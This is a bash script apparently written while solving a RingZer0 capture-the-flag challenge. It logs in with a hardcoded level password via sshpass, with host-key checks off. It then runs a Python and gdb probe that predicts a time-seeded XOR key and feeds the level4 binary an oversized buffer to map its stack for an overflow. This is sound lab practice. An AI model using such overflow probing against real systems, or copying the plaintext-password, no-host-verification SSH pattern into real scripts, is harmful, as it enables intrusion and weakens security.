#!/usr/bin/env bash
set -euo pipefail

HOST=challenges.ringzer0ctf.com
PORT=10080
USER=level4
PASS='VHDY2pdYVyXi08kupbos'

sshpass -p "$PASS" ssh \
  -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no \
  -o LogLevel=ERROR \
  -p "$PORT" "$USER@$HOST" 'python2 - <<'"'"'PY'"'"'
import ctypes
import os
import subprocess
import time

libc = ctypes.CDLL("libc.so.6")
now = int(time.time())
libc.srand(now)
key = libc.rand() & 0xff
desired = "A" * 600
raw = "".join(chr(ord(c) ^ key) for c in desired)
print("time=%d key=0x%02x raw_has_nul=%s" % (now, key, "\x00" in raw))

probe = "/tmp/level4_probe"
open(probe, "wb").write(open("/levels/level4", "rb").read())
os.chmod(probe, 0755)
cmd = [
    "gdb", "-q", "--batch",
    "-ex", "b *0x8049303",
    "-ex", "run",
    "-ex", "p/x $ebp",
    "-ex", "p/x $esp",
    "-ex", "x/12wx $ebp-0x110",
    "-ex", "x/12wx $ebp-0x10",
    "-ex", "info registers eip esp ebp",
    "--args", probe, raw,
]
subprocess.call(cmd, env={})
PY'
